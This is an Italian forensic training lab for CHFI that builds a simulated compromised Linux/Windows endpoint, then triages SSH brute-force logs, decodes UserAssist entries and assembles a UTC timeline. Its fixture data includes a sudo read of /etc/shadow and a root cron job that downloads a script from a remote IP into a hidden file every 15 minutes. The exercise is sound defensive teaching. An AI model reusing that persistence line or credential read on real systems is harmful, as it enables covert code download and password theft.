# Lab 02 — Analisi Artefatti OS, Timeline MACB & Correlazione Log

## Obiettivo
Simulare il triage forense di un endpoint compromesso in `/tmp/chfi_lab02`: analisi dei log di autenticazione Linux (`auth.log`), identificazione di meccanismi di persistenza (`cron`, `authorized_keys`), decodifica di artefatti di esecuzione Windows (`UserAssist` ROT13) e costruzione di una **timeline cronologica normalizzata in UTC**.

## Domini CHFI v11 Coperti
- **Dominio 3**: Windows & Linux Forensics (log di autenticazione, persistenza, `UserAssist`, EVTX IDs).
- **Dominio 2**: Analisi timestamp e ricostruzione timeline.

## Prerequisiti
- Ambiente Linux con `bash`, `awk`, `grep`, `sort`, `stat`, `python3`, `tr`.

---

## Step 1 — Generazione dello Scenario di Incidente (Artefatti Simulati)

Crea un dataset realistico in `/tmp/chfi_lab02` contenente log di autenticazione SSH, un file di crontab sospetto e un estratto di chiave `UserAssist` codificata in ROT13.

```bash
mkdir -p /tmp/chfi_lab02/{var/log,etc/cron.d,home/alice/.ssh,windows_artifacts}
cd /tmp/chfi_lab02

# 1. Log di autenticazione simulato (brute-force seguito da login riuscito e uso di sudo)
cat <<'EOF' > var/log/auth.log
2026-12-03T08:10:01Z srv-web01 sshd[1021]: Failed password for invalid user admin from 203.0.113.55 port 44120 ssh2
2026-12-03T08:10:03Z srv-web01 sshd[1022]: Failed password for alice from 203.0.113.55 port 44122 ssh2
2026-12-03T08:10:05Z srv-web01 sshd[1023]: Failed password for alice from 203.0.113.55 port 44124 ssh2
2026-12-03T08:11:12Z srv-web01 sshd[1030]: Accepted password for alice from 203.0.113.55 port 44200 ssh2
2026-12-03T08:12:45Z srv-web01 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
2026-12-03T08:14:02Z srv-web01 useradd[1105]: new user: name=svc_backup, UID=1005, GID=1005, home=/home/svc_backup, shell=/bin/bash
EOF

# 2. Meccanismo di persistenza simulato in cron.d
cat <<'EOF' > etc/cron.d/sys_health_check
# Job anomalo creato durante l'incidente
*/15 * * * * root /usr/bin/curl -s http://198.51.100.77/health.sh -o /tmp/.update && echo "SIMULATED_PERSISTENCE"
EOF

# 3. Estratto simulato di chiavi UserAssist Windows (nomi codificati in ROT13)
cat <<'EOF' > windows_artifacts/userassist_export.txt
P:\Hfref\nyvpr\Qbjaybnqf\fgntre_gbby.rkr|RunCount=3|LastExec=2026-12-03T08:05:10Z
P:\Jvaqbjf\Flfgrz32\pzq.rkr|RunCount=12|LastExec=2026-12-03T08:06:00Z
EOF
```

---

## Step 2 — Triage dei Log di Autenticazione e Identificazione Attaccante

Estrai gli IP con tentativi falliti, verifica se lo stesso IP ha poi ottenuto accesso e ispeziona le azioni privilegiate successive.

```bash
cd /tmp/chfi_lab02

echo "=== Conteggio Failed Password per IP ==="
grep "Failed password" var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -nr

echo "=== Login Riusciti ==="
grep "Accepted " var/log/auth.log

echo "=== Escalation & Creazione Account ==="
grep -E "(sudo:|useradd)" var/log/auth.log
```

### Output Atteso
- L'IP `203.0.113.55` registra 3 tentativi falliti alle `08:10:01Z–08:10:05Z`, seguiti da un accesso riuscito come `alice` alle `08:11:12Z`.
- Alle `08:12:45Z` viene letto `/etc/shadow` via `sudo`, e alle `08:14:02Z` viene creato l'account persistente `svc_backup`.

---

## Step 3 — Analisi Persistenza Linux e Decodifica Windows `UserAssist` (ROT13)

Ispeziona i job pianificati e decodifica le voci `UserAssist` per correlare l'attività su workstation Windows.

```bash
cd /tmp/chfi_lab02

echo "=== Controllo Cron Persistenza ==="
cat etc/cron.d/sys_health_check

echo "=== Decodifica Windows UserAssist (ROT13 -> Chiaro) ==="
tr 'A-Za-z' 'N-ZA-Mn-za-m' < windows_artifacts/userassist_export.txt
```

### Output Atteso (UserAssist Decodificato)
```text
C:\Users\alice\Downloads\stager_tool.exe|EhaPbhag=3|YnfgRkrp=2026-12-03G08:05:10M
C:\Windows\System32\cmd.exe|EhaPbhag=12|YnfgRkrp=2026-12-03G08:06:00M
```
*(Nota: nella realtà di Windows, solo il nome del valore di Registro è codificato in ROT13; il contatore e il timestamp FILETIME a 64 bit risiedono nel dato binario della chiave.)*

---

## Step 4 — Creazione di una Mini-Timeline Forense (UTC)

Unisci gli eventi estratti dai log in ordine cronologico stretto UTC per la sezione *Findings* del report peritale.

```bash
python3 - <<'EOF'
events = []
with open("/tmp/chfi_lab02/var/log/auth.log") as f:
    for line in f:
        ts, rest = line.strip().split(" ", 1)
        events.append((ts, "LINUX_AUTH", rest))

events.append(("2026-12-03T08:05:10Z", "WIN_USERASSIST", "Esecuzione C:\\Users\\alice\\Downloads\\stager_tool.exe (RunCount=3)"))
events.append(("2026-12-03T08:06:00Z", "WIN_USERASSIST", "Esecuzione C:\\Windows\\System32\\cmd.exe (RunCount=12)"))

for ts, src, msg in sorted(events, key=lambda x: x[0]):
    print(f"{ts} | {src:<14} | {msg}")
EOF
```

### Checklist di Verifica
- [ ] Identificato l'IP sorgente `203.0.113.55` e la sequenza brute-force -> logon -> privilege escalation -> nuovo account `svc_backup`.
- [ ] Rilevato il cron job sospetto in `etc/cron.d/sys_health_check`.
- [ ] Decodificati correttamente i percorsi `UserAssist` tramite ROT13.
- [ ] Costruita una timeline ordinata in UTC che unifica eventi Windows e Linux.

### Pulizia (Opzionale)
```bash
rm -rf /tmp/chfi_lab02
```
